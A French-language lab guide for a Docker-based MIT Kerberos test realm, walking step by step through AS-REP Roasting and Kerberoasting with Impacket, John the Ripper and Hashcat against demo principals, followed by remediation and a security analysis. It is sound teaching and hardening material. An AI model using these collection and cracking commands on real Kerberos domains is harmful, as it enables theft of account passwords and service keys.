# Étude expérimentale de la sécurité de MIT Kerberos

## AS-REP Roasting et Kerberoasting dans le laboratoire `LAB.TEST`

Ce document présente deux démonstrations d'attaques hors ligne sur une infrastructure MIT Kerberos V5. Les expériences sont réalisées sur des principaux créés spécifiquement dans le royaume privé `LAB.TEST`, à l'aide de mots de passe de démonstration. Elles permettent d'étudier l'influence de la préauthentification et de la robustesse des secrets Kerberos sur la résistance aux attaques par dictionnaire.

Les opérations décrites s'appliquent exclusivement au laboratoire Docker du projet. Les données cryptographiques, tickets et résultats obtenus restent locaux et ne sont pas destinés au dépôt Git.

## 1. Environnement et objectifs

Le laboratoire comprend un contrôleur de domaine Kerberos MIT (`kdc.lab.test`), un client Kerberos et un service applicatif (`app.lab.test`). Les échanges utilisent le royaume `LAB.TEST`. L'infrastructure repose sur Docker Compose et un réseau privé `mit-kerberos-lab_labnet`.

| Expérience | Principal de démonstration | Faiblesse étudiée | Outils |
|---|---|---|---|
| AS-REP Roasting | `asrep-demo@LAB.TEST` | Préauthentification désactivée et mot de passe faible | Impacket, convertisseur Python, John Jumbo |
| Kerberoasting | `roast/weak.lab.test@LAB.TEST` | Mot de passe faible associé à un principal de service | `kinit`, `kvno`, Impacket, Hashcat |

Les deux expériences procèdent à des essais **hors ligne** sur des données cryptographiques récupérées auprès du KDC. Elles ne constituent pas une rupture du chiffrement AES : les outils essaient de retrouver un mot de passe faible dont une clé Kerberos est dérivée.

### 1.1 Organisation des fichiers

À partir de la racine du laboratoire :

```text
Docker_comparison_deployment/kerberos-lab/
├── compose.yaml
├── app/
├── ca/
├── config/
├── kdc/
├── audit/
│   ├── Dockerfile
│   ├── fix_asrep_aes.py
│   ├── get_tgs_hash.py
│   ├── mots-lab.txt
│   ├── README-TP.md
│   └── out/
└── pki/                 # Généré localement, exclu de Git
```

`audit/Dockerfile` construit une image Python avec Impacket. `fix_asrep_aes.py` prépare les données AS-REP AES pour John Jumbo. `get_tgs_hash.py` extrait les données chiffrées d'un ticket de service depuis un cache Kerberos `ccache`. `audit/mots-lab.txt` contient uniquement des mots de passe fictifs. Le dossier `audit/out/` est réservé aux données produites pendant les expériences.

## 2. Préparation du laboratoire

Les commandes suivantes sont exécutées sur une machine Debian disposant de Docker Engine, du plugin Docker Compose et d'une infrastructure MIT Kerberos déjà initialisée conformément au guide de déploiement du projet.

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
sudo docker compose up -d kdc client
sudo docker compose ps
```

La commande `up -d` démarre les conteneurs en arrière-plan. L'option `ps` affiche leur état. Les fichiers de certificats requis par les montages de `compose.yaml` doivent avoir été générés lors de l'installation initiale, même si les expériences ci-dessous n'utilisent pas directement TLS.

### 2.1 Installer les outils sur l'hôte

```bash
sudo apt update
sudo apt install -y git build-essential libssl-dev zlib1g-dev \
  libgmp-dev libbz2-dev hashcat pocl-opencl-icd
hashcat --version
hashcat -I
```

`hashcat -I` affiche les périphériques de calcul disponibles. Le paquet `pocl-opencl-icd` permet d'utiliser OpenCL sur CPU lorsqu'un GPU compatible n'est pas disponible.

La variante Jumbo de John the Ripper fournit le format Kerberos AS-REP utilisé dans ce document :

```bash
mkdir -p ~/outils-kerberos
cd ~/outils-kerberos
git clone --depth 1 --branch bleeding-jumbo https://github.com/openwall/john.git
cd john/src
./configure
make -j"$(nproc)"
~/outils-kerberos/john/run/john --list=formats | grep -i krb5asrep
```

La dernière commande confirme la présence du format `krb5asrep` dans l'exécutable compilé.

### 2.2 Construire l'environnement Impacket

```bash
cd ~/Implementation-kerberos/Docker_comparison_deployment/kerberos-lab
sudo docker build -t kerberos-audit:lab ./audit
sudo docker run --rm --network none kerberos-audit:lab GetNPUsers.py -h
```

L'image `kerberos-audit:lab` contient Impacket et le script `get_tgs_hash.py`. Elle n'a pas besoin d'accéder aux clés privées ou à la base de données du KDC. Seule la collecte AS-REP nécessite une connexion au réseau Docker du laboratoire.

### 2.3 Préparer les données de travail

```bash
mkdir -p audit/out
chmod 700 audit/out
printf 'password\nazerty\nadmin123\nKerberos2026!\nRoast2026!\n' > audit/mots-lab.txt
```

Le dictionnaire regroupe des candidats de démonstration. Les mots de passe choisis lors de la création des principaux doivent correspondre à ceux attendus pour chaque expérience. Aucun mot de passe de production ne doit être placé dans ce fichier.

## 3. AS-REP Roasting

### 3.1 Principe

Lorsqu'un compte Kerberos n'exige pas de préauthentification, le KDC peut renvoyer une réponse AS-REP chiffrée avec une clé dérivée du secret de ce compte, sans que le demandeur ait préalablement démontré la connaissance de ce secret. La réponse obtenue peut ensuite être soumise à un dictionnaire hors ligne.

### 3.2 Créer le principal de test

```bash
sudo docker compose exec kdc kadmin.local -q 'addprinc asrep-demo'
```

Définir le mot de passe de démonstration **`Kerberos2026!`** lorsque `kadmin.local` le demande.

```bash
sudo docker compose exec kdc kadmin.local -q \
  'modprinc -requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q 'getprinc asrep-demo'
```

`addprinc` crée le principal, `modprinc -requires_preauth` désactive l'exigence de préauthentification pour ce compte et `getprinc` permet d'examiner ses attributs.

### 3.3 Récupérer la réponse AS-REP avec Impacket

```bash
printf 'asrep-demo\n' > audit/out/users.txt

sudo docker run --rm \
  --network mit-kerberos-lab_labnet \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab \
  GetNPUsers.py LAB.TEST/ \
    -no-pass \
    -usersfile /work/users.txt \
    -dc-ip kdc.lab.test \
    -format hashcat \
    -outputfile /work/asrep.raw
```

| Paramètre | Fonction |
|---|---|
| `--network mit-kerberos-lab_labnet` | Accès au KDC depuis le réseau isolé du laboratoire. |
| `-v "$PWD/audit/out:/work"` | Partage du répertoire de résultats entre l'hôte et le conteneur. |
| `-no-pass` | Demande sans fournir le mot de passe du compte ciblé. |
| `-usersfile` | Limitation de la collecte au principal de test. |
| `-dc-ip` | Adresse du KDC sur le réseau Docker. |
| `-outputfile` | Écriture des données AS-REP récupérées. |

Le début de la sortie peut être inspecté sans afficher la totalité des données :

```bash
cut -c 1-65 audit/out/asrep.raw
```

Avec Impacket 0.13.1 et AES256, la représentation observée dans ce laboratoire est structurée comme suit :

```text
$krb5asrep$18$asrep-demo$LAB.TEST$HEX1$HEX2
```

Le type de chiffrement `18` correspond à AES256 ; le type `17` correspond à AES128. Les valeurs `HEX1` et `HEX2` représentent les champs hexadécimaux chiffrés.

### 3.4 Convertir les données pour John Jumbo

Le script `audit/fix_asrep_aes.py` doit reconnaître les sorties Impacket à **sept champs** (en comptant le champ vide initial créé par `split('$')`), ainsi que la variante historique à cinq champs. Il reconstitue les données AES et isole les douze derniers octets du contrôle d'intégrité pour produire une entrée compatible avec le format John utilisé dans le laboratoire.

```bash
python3 audit/fix_asrep_aes.py \
  audit/out/asrep.raw \
  audit/out/asrep.john

cut -c 1-55 audit/out/asrep.john
```

Pour le compte de test AES256, le préfixe attendu est :

```text
$krb5asrep$18$LAB.TESTasrep-demo$
```

Cette commande s'exécute **directement sur Debian** : aucun appel Docker n'est requis pour le convertisseur. La conversion ne récupère aucun mot de passe, elle reformate seulement les données chiffrées.

### 3.5 Réaliser les essais hors ligne avec John

```bash
~/outils-kerberos/john/run/john \
  --format=krb5asrep \
  --wordlist=audit/mots-lab.txt \
  audit/out/asrep.john

~/outils-kerberos/john/run/john \
  --show --format=krb5asrep \
  audit/out/asrep.john
```

`--format=krb5asrep` sélectionne le format AS-REP ; `--wordlist` fournit les candidats ; `--show` affiche les résultats retrouvés. Si le principal utilise bien `Kerberos2026!`, le dictionnaire et les paramètres cryptographiques sont cohérents, John peut retrouver ce secret.

### 3.6 Réactiver la préauthentification

```bash
sudo docker compose exec kdc kadmin.local -q \
  'modprinc +requires_preauth asrep-demo'
sudo docker compose exec kdc kadmin.local -q \
  'cpw -randkey asrep-demo'
```

La première commande rétablit l'exigence de préauthentification. La seconde remplace le mot de passe faible par une clé aléatoire pour neutraliser le secret de démonstration. Cette dernière mesure est adaptée à un principal de test qui n'est plus utilisé par un client.

## 4. Kerberoasting

### 4.1 Principe

Un client Kerberos authentifié peut demander au TGS un ticket destiné à un principal de service. Une partie du ticket est chiffrée avec la clé de longue durée du service. Lorsque cette clé est dérivée d'un mot de passe faible, les données du ticket peuvent être utilisées pour tester des candidats hors ligne.

L'expérience utilise un principal dédié. Elle ne modifie pas le principal de l'application `HTTP/app.lab.test`, dont la clé est générée aléatoirement.

### 4.2 Créer le principal de service

```bash
sudo docker compose exec kdc kadmin.local -q \
  'addprinc roast/weak.lab.test'
```

Définir le mot de passe de démonstration **`Roast2026!`** à l'invite. Aucun processus serveur supplémentaire n'est nécessaire pour demander un ticket associé à ce principal.

### 4.3 Obtenir un ticket de service

```bash
sudo docker compose exec client kdestroy || true
sudo docker compose exec client kinit alice@LAB.TEST
sudo docker compose exec client kvno roast/weak.lab.test@LAB.TEST
sudo docker compose exec client klist -e
```

`kdestroy` efface le cache de tickets du client. `kinit` obtient un TGT après authentification d'Alice. `kvno` demande un ticket pour le principal du service de démonstration. `klist -e` affiche les tickets présents dans le cache et les types de chiffrement.

Copier ensuite le cache sur l'hôte :

```bash
sudo docker compose cp \
  client:/tmp/krb5cc_client \
  ./audit/out/roast.ccache
```

Le fichier `roast.ccache` contient des tickets et doit rester privé.

### 4.4 Extraire les données cryptographiques du ticket

```bash
sudo docker run --rm --network none \
  -v "$PWD/audit/out:/work" \
  kerberos-audit:lab \
  python /opt/audit/get_tgs_hash.py \
    /work/roast.ccache \
    roast/weak.lab.test@LAB.TEST \
    /work/roast.hash
```

Le script lit le cache avec Impacket, identifie le ticket du principal spécifié, décode sa structure Kerberos et extrait la partie chiffrée. Il prépare ensuite les données pour Hashcat, sans déchiffrer le ticket ni retrouver le secret.

Le script annonce le type de chiffrement du ticket :

| Type Kerberos | Algorithme | Mode Hashcat |
|---|---|---|
| `17` | AES128 | `19600` |
| `18` | AES256 | `19700` |

### 4.5 Essais hors ligne avec Hashcat

Pour un ticket de type `18` (AES256) :

```bash
hashcat -m 19700 -a 0 \
  audit/out/roast.hash \
  audit/mots-lab.txt \
  --potfile-path "$PWD/audit/out/hashcat-tgs.pot"

hashcat -m 19700 --show \
  audit/out/roast.hash \
  --potfile-path "$PWD/audit/out/hashcat-tgs.pot"
```

Le mode `19700` sélectionne le traitement des tickets de service Kerberos AES256 ; `-a 0` active l'attaque par dictionnaire. Pour un ticket de type `17`, remplacer `19700` par `19600` dans les deux commandes. L'option `--potfile-path` conserve les résultats localement.

Si le mot de passe `Roast2026!` correspond à la clé du principal de test et que le format de ticket est compatible, Hashcat peut retrouver le candidat. Le résultat dépend du sel réellement utilisé pour dériver la clé du service ; le script applique le sel Kerberos MIT standard présumé pour ce principal.

### 4.6 Remplacer la clé faible

```bash
sudo docker compose exec kdc kadmin.local -q \
  'cpw -randkey roast/weak.lab.test'
```

`cpw -randkey` remplace le secret faible du principal par une clé aléatoire. Dans une infrastructure disposant d'un véritable service associé à ce principal, une rotation de clé nécessiterait également de mettre à jour sa keytab.

## 5. Analyse de sécurité

Les deux expériences mettent en évidence le rôle des **conditions de configuration** et des **secrets de longue durée**. L'AS-REP Roasting exploite l'absence de préauthentification sur un compte, tandis que le Kerberoasting exploite la possibilité de demander un ticket de service dont la clé de chiffrement repose sur un mot de passe faible.

Le chiffrement AES n'est pas compromis par ces expériences. Les attaques consistent à calculer des clés candidates à partir de mots de passe d'un dictionnaire, puis à vérifier leur correspondance avec les données cryptographiques recueillies. Un mot de passe suffisamment fort ou une clé de service aléatoire réduit fortement la faisabilité de cette approche.

Les mesures de protection étudiées sont la préauthentification des comptes, l'emploi de secrets robustes ou aléatoires pour les services, la limitation des droits de gestion du KDC et le renouvellement des secrets lorsqu'une exposition est suspectée.

## 6. Problèmes techniques courants

**Le script AS-REP affiche `Format non AES 17/18`.** Le fichier issu d'Impacket 0.13.1 peut contenir sept champs, alors qu'un ancien convertisseur n'en accepte que cinq. Le convertisseur du dépôt doit prendre en charge les deux structures. Le préfixe d'`asrep.raw` permet d'identifier le type (`17` ou `18`).

**Le conteneur indique `can't open file '/opt/audit/convert_asrep.py'`.** Ce projet utilise `fix_asrep_aes.py`, et non `convert_asrep.py`. Pour convertir les réponses AS-REP, exécuter `python3 audit/fix_asrep_aes.py` sur l'hôte.

**Le conteneur ne retrouve pas un script récemment modifié.** Les scripts copiés dans une image Docker ne sont pas synchronisés avec les fichiers de l'hôte. Reconstruire l'image : `sudo docker build -t kerberos-audit:lab ./audit`.

**Le KDC ne répond pas depuis Impacket.** Vérifier `sudo docker compose ps` et le nom du réseau Docker. Le conteneur de collecte doit être connecté à `mit-kerberos-lab_labnet`.

**John ne retrouve aucun mot de passe.** Comparer le mot de passe choisi à la création du principal avec les entrées du dictionnaire, puis vérifier le type AES et le format converti. Un format syntaxiquement accepté ne garantit pas à lui seul que le sel et les données sont corrects.

**Hashcat refuse le format ou n'affiche aucun périphérique.** Vérifier respectivement le type de ticket et le mode `19600`/`19700`, ou exécuter `hashcat -I` pour inspecter l'environnement OpenCL.

**Docker refuse de monter un certificat comme fichier.** Les répertoires `pki/` sont exclus du dépôt Git. Les certificats doivent être générés lors du déploiement initial avant `docker compose up`, faute de quoi un montage peut viser un dossier créé à la place d'un fichier.

## 7. Nettoyage de l'environnement

Les principaux temporaires peuvent être supprimés après les expériences :

```bash
sudo docker compose exec kdc kadmin.local -q \
  'delprinc -force asrep-demo'
sudo docker compose exec kdc kadmin.local -q \
  'delprinc -force roast/weak.lab.test'
sudo docker compose exec client kdestroy || true
```

Supprimer les résultats et les caches contenant les données de l'expérience :

```bash
sudo rm -f audit/out/asrep.raw audit/out/asrep.john \
  audit/out/users.txt audit/out/roast.ccache \
  audit/out/roast.hash audit/out/hashcat-tgs.pot
```

La commande `sudo docker compose down` arrête ensuite les services sans supprimer le volume persistant du KDC. L'option `-v` ne doit pas être utilisée si l'on souhaite conserver la base Kerberos.

Les chemins `pki/`, `secrets/` et `audit/out/` doivent rester exclus du versionnement Git.

## Références

- [MIT Kerberos — documentation officielle](https://web.mit.edu/kerberos/krb5-latest/doc/)
- [Impacket — Fortra](https://github.com/fortra/impacket)
- [John the Ripper — Jumbo](https://github.com/openwall/john)
- [Hashcat — documentation et modes](https://hashcat.net/wiki/)
